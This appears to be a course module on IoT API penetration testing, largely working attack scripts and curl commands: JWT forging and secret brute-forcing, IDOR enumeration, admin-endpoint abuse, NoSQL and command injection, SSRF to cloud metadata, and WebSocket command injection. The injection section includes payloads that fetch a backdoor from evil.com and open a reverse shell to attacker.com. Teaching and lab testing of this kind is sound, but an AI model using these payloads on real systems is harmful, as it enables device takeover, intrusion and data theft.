# IoT API Security Testing

## Learning Objectives
- Test REST, GraphQL, and WebSocket APIs used by IoT platforms
- Discover hidden API endpoints and undocumented functionality
- Exploit common IoT API vulnerabilities (BOLA, BFLA, injection)
- Bypass authentication and authorization in IoT cloud APIs
- Automate IoT API security testing

## 1. IoT API Architecture

### 1.1 Common IoT API Patterns
```
IoT API Communication Flow:
┌────────────┐     ┌──────────────┐     ┌─────────────┐
│ IoT Device │────>│ API Gateway  │────>│ Cloud       │
│            │<────│ (REST/MQTT)  │<────│ Backend     │
└────────────┘     └──────────────┘     └──────┬──────┘
                                               │
┌────────────┐     ┌──────────────┐            │
│ Mobile App │────>│ REST/GraphQL │────────────┘
│            │<────│   API        │
└────────────┘     └──────────────┘

Common Endpoints:
/api/v1/devices          - Device management
/api/v1/devices/{id}     - Specific device
/api/v1/telemetry        - Sensor data
/api/v1/commands         - Device commands
/api/v1/firmware         - OTA updates
/api/v1/users            - User management
/api/v1/oauth/token      - Authentication
```

### 1.2 API Discovery
```bash
# Passive discovery from mobile app
# Intercept with mitmproxy
mitmproxy --mode regular -p 8080 --ssl-insecure

# Extract API endpoints from APK
apktool d iot_app.apk -o decompiled/
grep -rn "http\|https\|api\|endpoint" decompiled/ | grep -v ".smali"

# Search for API keys in decompiled app
grep -rn "api[_-]key\|apikey\|secret\|token\|password" decompiled/

# Active endpoint discovery with ffuf
ffuf -u https://api.iot-vendor.com/api/v1/FUZZ \
  -w /usr/share/wordlists/dirb/common.txt \
  -H "Authorization: Bearer <token>" \
  -mc 200,201,301,302,403

# API documentation discovery
for path in /swagger /swagger-ui /api-docs /openapi.json /swagger.json /docs /redoc; do
  curl -s -o /dev/null -w "%{http_code} %{url}" https://api.iot-vendor.com$path
done

# GraphQL introspection
curl -s -X POST https://api.iot-vendor.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name type { name } } } } }"}'
```

## 2. Authentication Testing

### 2.1 Token Analysis
```python
#!/usr/bin/env python3
"""Analyze and attack IoT API authentication tokens"""

import jwt
import base64
import json
import requests
from datetime import datetime

class IoTTokenAnalyzer:
    def __init__(self, token):
        self.token = token
        self.findings = []

    def analyze_jwt(self):
        """Decode and analyze JWT without verification"""
        try:
            # Decode header
            header = jwt.get_unverified_header(self.token)
            print(f"[*] Algorithm: {header.get('alg', 'unknown')}")
            print(f"[*] Type: {header.get('typ', 'unknown')}")

            # Decode payload
            payload = jwt.decode(self.token, options={"verify_signature": False})
            print(f"[*] Payload: {json.dumps(payload, indent=2)}")

            # Check expiration
            if 'exp' in payload:
                exp = datetime.fromtimestamp(payload['exp'])
                print(f"[*] Expires: {exp}")
                if exp > datetime.now():
                    print("[!] Token is still valid")

            # Check for weak algorithms
            if header.get('alg') == 'none':
                self.findings.append("CRITICAL: Algorithm 'none' - token not signed!")
            elif header.get('alg') == 'HS256':
                self.findings.append("INFO: HS256 - try brute-forcing the secret")

            # Check for sensitive data in payload
            sensitive_keys = ['password', 'secret', 'ssn', 'credit_card', 'api_key']
            for key in payload:
                if any(s in key.lower() for s in sensitive_keys):
                    self.findings.append(f"WARNING: Sensitive data in token: {key}")

            return payload
        except Exception as e:
            print(f"[-] Not a valid JWT: {e}")
            return None

    def test_none_algorithm(self):
        """Test algorithm none attack"""
        try:
            payload = jwt.decode(self.token, options={"verify_signature": False})
            # Create token with alg=none
            header = {"alg": "none", "typ": "JWT"}
            header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b'=')
            payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=')
            forged_token = f"{header_b64.decode()}.{payload_b64.decode()}."
            return forged_token
        except Exception as e:
            print(f"[-] None algorithm attack failed: {e}")
            return None

    def brute_force_hs256(self, wordlist="/usr/share/wordlists/rockyou.txt"):
        """Brute-force HS256 JWT secret"""
        with open(wordlist, 'r', errors='ignore') as f:
            for line in f:
                secret = line.strip()
                try:
                    jwt.decode(self.token, secret, algorithms=["HS256"])
                    print(f"[+] SECRET FOUND: {secret}")
                    return secret
                except jwt.InvalidSignatureError:
                    continue
        print("[-] Secret not found in wordlist")
        return None

# Usage
token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
analyzer = IoTTokenAnalyzer(token)
analyzer.analyze_jwt()
```

### 2.2 OAuth Flow Attacks
```bash
# Test for open redirect in OAuth
curl -v "https://api.iot-vendor.com/oauth/authorize?client_id=APP&redirect_uri=https://evil.com/callback&response_type=code"

# Test for PKCE bypass
curl -X POST https://api.iot-vendor.com/oauth/token \
  -d "grant_type=authorization_code&code=AUTH_CODE&client_id=APP" \
  # Missing code_verifier - should fail with PKCE

# Token refresh without proper validation
curl -X POST https://api.iot-vendor.com/oauth/token \
  -d "grant_type=refresh_token&refresh_token=REFRESH_TOKEN&client_id=DIFFERENT_CLIENT"

# Test device authorization grant (RFC 8628)
curl -X POST https://api.iot-vendor.com/oauth/device \
  -d "client_id=IOT_DEVICE&scope=device:control"
```

## 3. Authorization Testing (BOLA/IDOR)

### 3.1 Broken Object Level Authorization
```python
#!/usr/bin/env python3
"""Test for BOLA/IDOR in IoT APIs"""

import requests
import itertools

class BOLATester:
    def __init__(self, base_url, auth_token):
        self.base_url = base_url
        self.headers = {"Authorization": f"Bearer {auth_token}"}
        self.results = []

    def test_device_access(self, own_device_id, test_range=100):
        """Test if we can access other users' devices"""
        # Numeric ID enumeration
        for device_id in range(1, test_range + 1):
            if device_id == own_device_id:
                continue
            url = f"{self.base_url}/api/v1/devices/{device_id}"
            r = requests.get(url, headers=self.headers)
            if r.status_code == 200:
                self.results.append({
                    "type": "BOLA",
                    "endpoint": url,
                    "status": r.status_code,
                    "data_leaked": len(r.text)
                })
                print(f"[VULN] Accessed device {device_id}: {r.text[:200]}")

    def test_uuid_prediction(self, known_uuid):
        """Test UUID-based IDOR with pattern analysis"""
        # Some IoT platforms use sequential UUIDs
        import uuid
        base_int = uuid.UUID(known_uuid).int
        for offset in range(-10, 11):
            test_uuid = str(uuid.UUID(int=base_int + offset))
            url = f"{self.base_url}/api/v1/devices/{test_uuid}"
            r = requests.get(url, headers=self.headers)
            if r.status_code == 200 and test_uuid != known_uuid:
                print(f"[VULN] Sequential UUID access: {test_uuid}")

    def test_mass_assignment(self, device_id):
        """Test for mass assignment on device update"""
        payloads = [
            {"name": "test", "role": "admin"},
            {"name": "test", "owner_id": "1"},
            {"name": "test", "is_admin": True},
            {"name": "test", "firmware_url": "http://evil.com/firmware.bin"},
            {"name": "test", "debug_mode": True},
        ]
        for payload in payloads:
            url = f"{self.base_url}/api/v1/devices/{device_id}"
            r = requests.patch(url, json=payload, headers=self.headers)
            if r.status_code in [200, 201]:
                print(f"[VULN] Mass assignment accepted: {payload}")

tester = BOLATester("https://api.iot-vendor.com", "your_token")
tester.test_device_access(own_device_id=42)
```

### 3.2 Function-Level Authorization (BFLA)
```bash
# Test admin endpoints with regular user token
# Device management
curl -X DELETE "https://api.iot-vendor.com/api/v1/devices/1" -H "Authorization: Bearer USER_TOKEN"
curl -X POST "https://api.iot-vendor.com/api/v1/devices/1/firmware" -H "Authorization: Bearer USER_TOKEN"

# User management
curl -X GET "https://api.iot-vendor.com/api/v1/admin/users" -H "Authorization: Bearer USER_TOKEN"
curl -X POST "https://api.iot-vendor.com/api/v1/admin/users" -H "Authorization: Bearer USER_TOKEN" \
  -d '{"username":"hacker","role":"admin"}'

# System configuration
curl -X GET "https://api.iot-vendor.com/api/v1/system/config" -H "Authorization: Bearer USER_TOKEN"
curl -X PUT "https://api.iot-vendor.com/api/v1/system/debug" -H "Authorization: Bearer USER_TOKEN" \
  -d '{"enabled": true}'

# HTTP method tampering
for method in GET POST PUT DELETE PATCH OPTIONS HEAD; do
  curl -X $method "https://api.iot-vendor.com/api/v1/admin/dashboard" \
    -H "Authorization: Bearer USER_TOKEN" \
    -o /dev/null -w "$method: %{http_code}\n"
done
```

## 4. Injection Attacks

### 4.1 Command Injection in IoT APIs
```bash
# Device name/config fields often passed to system commands
curl -X PUT "https://api.iot-vendor.com/api/v1/devices/1" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"name": "device; cat /etc/passwd"}'

# Firmware URL injection
curl -X POST "https://api.iot-vendor.com/api/v1/devices/1/update" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"firmware_url": "http://evil.com/shell.bin; wget http://evil.com/backdoor -O /tmp/bd; chmod +x /tmp/bd"}'

# Network configuration injection
curl -X PUT "https://api.iot-vendor.com/api/v1/devices/1/network" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"dns_server": "8.8.8.8; nc -e /bin/sh attacker.com 4444"}'

# SSRF via device ping/diagnostic features
curl -X POST "https://api.iot-vendor.com/api/v1/devices/1/diagnostics" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"action": "ping", "target": "http://169.254.169.254/latest/meta-data/"}'
```

### 4.2 NoSQL Injection (MongoDB-backed IoT platforms)
```bash
# Authentication bypass
curl -X POST "https://api.iot-vendor.com/api/v1/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'

# Data extraction
curl -X GET "https://api.iot-vendor.com/api/v1/devices?name[\$regex]=.*" \
  -H "Authorization: Bearer TOKEN"

# Operator injection
curl -X GET "https://api.iot-vendor.com/api/v1/telemetry?device_id[\$ne]=null&limit=10000" \
  -H "Authorization: Bearer TOKEN"
```

## 5. Rate Limiting & DoS Testing

### 5.1 API Rate Limit Testing
```python
#!/usr/bin/env python3
"""Test IoT API rate limiting"""

import requests
import time
import threading
from concurrent.futures import ThreadPoolExecutor

class RateLimitTester:
    def __init__(self, base_url, token):
        self.base_url = base_url
        self.headers = {"Authorization": f"Bearer {token}"}
        self.results = {"success": 0, "rate_limited": 0, "errors": 0}

    def send_request(self, endpoint):
        try:
            r = requests.get(f"{self.base_url}{endpoint}", headers=self.headers, timeout=5)
            if r.status_code == 429:
                self.results["rate_limited"] += 1
                return "rate_limited"
            elif r.status_code == 200:
                self.results["success"] += 1
                return "success"
            else:
                self.results["errors"] += 1
                return f"error_{r.status_code}"
        except Exception:
            self.results["errors"] += 1
            return "error"

    def test_rate_limit(self, endpoint, num_requests=1000, concurrency=50):
        print(f"[*] Testing rate limit: {num_requests} requests, {concurrency} concurrent")
        start = time.time()
        with ThreadPoolExecutor(max_workers=concurrency) as executor:
            futures = [executor.submit(self.send_request, endpoint) for _ in range(num_requests)]
            for f in futures:
                f.result()
        elapsed = time.time() - start
        print(f"[*] Results: {self.results}")
        print(f"[*] Time: {elapsed:.2f}s ({num_requests/elapsed:.0f} req/s)")

        if self.results["rate_limited"] == 0:
            print("[VULN] No rate limiting detected!")
        else:
            print(f"[INFO] Rate limited after ~{self.results['success']} requests")

tester = RateLimitTester("https://api.iot-vendor.com", "token")
tester.test_rate_limit("/api/v1/devices", num_requests=500, concurrency=20)
```

## 6. WebSocket API Testing

### 6.1 WebSocket Exploitation
```python
#!/usr/bin/env python3
"""Test IoT WebSocket APIs"""

import websocket
import json
import ssl
import threading

class IoTWebSocketTester:
    def __init__(self, ws_url, auth_token=None):
        self.ws_url = ws_url
        self.auth_token = auth_token
        self.messages = []

    def connect_and_sniff(self, duration=60):
        """Connect to WebSocket and capture messages"""
        headers = {}
        if self.auth_token:
            headers["Authorization"] = f"Bearer {self.auth_token}"

        ws = websocket.WebSocketApp(
            self.ws_url,
            header=headers,
            on_message=lambda ws, msg: self._on_message(msg),
            on_error=lambda ws, err: print(f"Error: {err}"),
            on_open=lambda ws: print("[*] Connected to WebSocket")
        )

        thread = threading.Thread(target=ws.run_forever, kwargs={"sslopt": {"cert_reqs": ssl.CERT_NONE}})
        thread.daemon = True
        thread.start()

        import time
        time.sleep(duration)
        ws.close()
        return self.messages

    def inject_commands(self, ws_url, payloads):
        """Send malicious payloads via WebSocket"""
        ws = websocket.create_connection(ws_url, sslopt={"cert_reqs": ssl.CERT_NONE})

        test_payloads = [
            {"type": "command", "device_id": "*", "action": "reboot"},
            {"type": "subscribe", "topic": "#"},  # MQTT wildcard
            {"type": "command", "device_id": "1", "action": "update", "url": "http://evil.com/fw.bin"},
            {"type": "admin", "action": "list_users"},
        ]

        for payload in test_payloads:
            ws.send(json.dumps(payload))
            result = ws.recv()
            print(f"[*] Sent: {payload}")
            print(f"[*] Received: {result}")

        ws.close()

    def _on_message(self, message):
        self.messages.append(message)
        print(f"[MSG] {message[:200]}")

tester = IoTWebSocketTester("wss://api.iot-vendor.com/ws/devices")
tester.connect_and_sniff(duration=30)
```

## 7. Automated API Testing with Burp Suite

### 7.1 Burp Suite Configuration for IoT APIs
```
Proxy Configuration:
1. Set up proxy on 127.0.0.1:8080
2. Configure IoT device/app to use proxy
3. Install Burp CA certificate on device

Scanner Settings for IoT:
- Enable "Follow redirections: Always"
- Set max crawl depth: 10
- Enable JavaScript analysis
- Add custom insertion points for device IDs and tokens

Extensions for IoT API Testing:
- Autorize: Automatic BOLA/BFLA testing
- JSON Web Tokens: JWT manipulation
- GraphQL Raider: GraphQL testing
- InQL: GraphQL introspection scanner
- Param Miner: Hidden parameter discovery
```

### 7.2 Custom Burp Extension for IoT
```python
# Burp extension for IoT device ID enumeration
from burp import IBurpExtender, IScannerCheck, IScanIssue
import re

class BurpExtender(IBurpExtender, IScannerCheck):
    def registerExtenderCallbacks(self, callbacks):
        self.callbacks = callbacks
        self.helpers = callbacks.getHelpers()
        callbacks.setExtensionName("IoT Device ID Scanner")
        callbacks.registerScannerCheck(self)

    def doPassiveScan(self, baseRequestResponse):
        response = self.helpers.bytesToString(baseRequestResponse.getResponse())
        # Look for device IDs, serial numbers, MAC addresses
        patterns = [
            r'"device_id"\s*:\s*"([^"]+)"',
            r'"serial"\s*:\s*"([^"]+)"',
            r'"mac"\s*:\s*"([0-9A-Fa-f:]{17})"',
            r'"firmware_version"\s*:\s*"([^"]+)"',
        ]
        issues = []
        for pattern in patterns:
            matches = re.findall(pattern, response)
            if matches:
                issues.append(self._create_issue(baseRequestResponse, pattern, matches))
        return issues if issues else None
```

## 8. Hands-On Lab: Complete API Pentest

### Lab Setup
```bash
# Deploy vulnerable IoT API (DVID-API)
git clone https://github.com/yourrepo/vulnerable-iot-api.git
cd vulnerable-iot-api
docker-compose up -d

# Endpoints available:
# POST   /api/auth/login
# GET    /api/devices
# GET    /api/devices/:id
# PUT    /api/devices/:id
# POST   /api/devices/:id/command
# GET    /api/telemetry/:device_id
# POST   /api/firmware/upload
# GET    /api/admin/users  (admin only)
# WS     /ws/devices
```

### Exercise Checklist
1. Discover all API endpoints using fuzzing
2. Analyze authentication mechanism (JWT/OAuth)
3. Test for BOLA by accessing other devices
4. Test for BFLA by accessing admin endpoints
5. Attempt injection attacks on device commands
6. Test rate limiting on authentication endpoint
7. Analyze WebSocket communications
8. Chain vulnerabilities for maximum impact
9. Write a comprehensive API security report

## Summary
- Map and discover IoT API endpoints systematically
- Test authentication (JWT attacks, OAuth flaws, credential stuffing)
- Exploit authorization flaws (BOLA/IDOR, BFLA, mass assignment)
- Perform injection attacks specific to IoT (command, NoSQL, SSRF)
- Test real-time protocols (WebSocket, MQTT over WebSocket)
- Automate testing with Burp Suite and custom scripts

---
*Next Module: [Wireless Exploitation](../07-wireless/wifi-hacking.md)*
